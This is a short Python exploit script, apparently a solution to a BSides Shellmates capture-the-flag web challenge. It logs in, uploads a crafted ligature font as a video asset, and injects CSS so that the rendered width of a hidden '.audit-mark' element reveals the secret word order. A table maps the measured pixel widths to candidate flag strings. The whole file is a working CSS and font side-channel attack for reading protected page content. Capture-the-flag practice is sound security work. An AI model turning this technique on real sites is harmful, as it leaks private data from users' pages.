#!/usr/bin/env python3
"""Upload a ligature font whose width reveals the word order, then measure."""
import requests, json
from review_measure import measure

WEB = 'https://web-cursor-parallax.challenges.bsides.shellmates.club'
VID = json.load(open('video2.json'))['video']

user, pw = open('account2.txt').read().split()
s = requests.Session()
s.post(WEB + '/login', data={'username': user, 'password': pw})
with open('ligtest.ttf', 'rb') as fh:
    r = s.post(f'{WEB}/studio/videos/{VID}/assets',
               files={'files': ('ligtest.ttf', fh.read(), 'font/ttf')})
print('upload', r.status_code, flush=True)

css = (f'@font-face{{font-family:probe;src:url(/assets/{VID}/ligtest.ttf)}}'
       ' .audit-mark{font-family:probe !important;font-size:20px !important}'
       ' .audit-label,.audit-note{display:none !important}'
       ' html,body{overflow:hidden !important}'
       ' .review-attachment{flex-basis:1200px !important;width:1200px !important}'
       ' .review-attachment iframe{width:1200px !important}')
res = measure(css, video_id=VID, account='account2.txt')
print('result:', res, flush=True)
if res:
    x = res[0]
    table = {686: 'th3_curs0r_kn0ws_th3_w4y',
             680: 'th3_th3_kn0ws_curs0r_w4y',
             566: 'th3_kn0ws_th3_curs0r_w4y'}
    print('order:', table.get(x, 'unknown x=%d' % x), flush=True)
